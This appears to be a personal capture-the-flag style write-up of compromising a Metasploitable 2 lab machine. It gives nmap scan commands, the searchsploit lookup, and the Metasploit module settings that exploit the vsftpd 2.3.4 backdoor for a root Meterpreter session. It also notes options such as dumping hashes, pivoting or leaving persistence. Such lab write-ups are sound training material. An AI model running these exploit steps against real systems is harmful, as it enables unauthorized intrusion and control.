# Metasploitable 2 — Writeup

**Target:** 192.168.56.141
**Date:** 2026-10-16
**Attacker:** Parrot OS 7.4

---

## Summary

Rooted Metasploitable 2 via vsftpd 2.3.4 backdoor (CVE-2011-2523). Gained root shell on port 6200 without authentication.

**Privilege level achieved:** root

---

## Reconnaissance

### Port Scan

Command:
```bash
sudo nmap -p- --min-rate 5000 -T4 192.168.56.141
```

Key findings:

    21/tcp open ftp vsftpd 2.3.4

    22/tcp open ssh OpenSSH 4.7p1

    23/tcp open telnet

    25/tcp open smtp

    53/tcp open domain

    80/tcp open http Apache 2.2.8

    111/tcp open rpcbind

    139/tcp open netbios-ssn

    445/tcp open microsoft-ds (Samba 3.0.20)

    3306/tcp open mysql 5.0.51a

    5900/tcp open vnc

Service Enumeration

Command:
bash

sudo nmap -sC -sV -Pn -p 21,22,23,25,53,80,111,139,445,3306,5900 192.168.56.141

Key finding:

    vsftpd 2.3.4 on port 21 (known backdoor)

    Anonymous FTP login allowed

Exploitation
Vulnerability: vsftpd 2.3.4 Backdoor (CVE-2011-2523)

Description: The vsftpd 2.3.4 source code was compromised in 2011. A backdoor was inserted that opens a root shell on port 6200 when a username ending in :) is used during FTP login.

Search for exploit:
bash

searchsploit vsftpd 2.3.4

Found:

    unix/remote/17491.rb (Metasploit)

    unix/remote/49757.py (Python PoC)

Method 1: Python PoC (Failed)

Tried python3 49757.py 192.168.56.141 — got ConnectionRefusedError on port 6200. Timing issue with the backdoor.
Method 2: Metasploit (Successful)
bash

msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.141
set LHOST 192.168.56.1
set LPORT 4444
run

Result:
text

[+] Backdoor has been spawned!
[*] Meterpreter session 1 opened

Post-Exploitation
Confirmed Access
text

getuid → Server username: root
sysinfo → Ubuntu 8.04, Linux 2.6.24-16-server

Proof
bash

whoami  → root
hostname → metasploitable
id → uid=0(root) gid=0(root)

Loot

    Full root access to the target

    /etc/passwd visible

    Potential to dump hashes, pivot, or leave persistence

Lessons Learned

    Service version detection is critical — the exact version (2.3.4) identified a known CVE

    searchsploit quickly finds public exploits

    Python PoCs sometimes fail due to timing; Metasploit handles it better

    Metasploit's check function confirms vulnerability before exploitation

    Root access via backdoor = instant win, no privilege escalation needed

Timeline

    18:18 — Port scan

    18:22 — Service/version scan

    19:10 — Manual netcat trigger attempt (failed)

    19:11 — Metasploit exploit successful

Time from scan to root: ~53 minutes
Screenshots / Evidence

See scans/ directory for full Nmap output.

```

```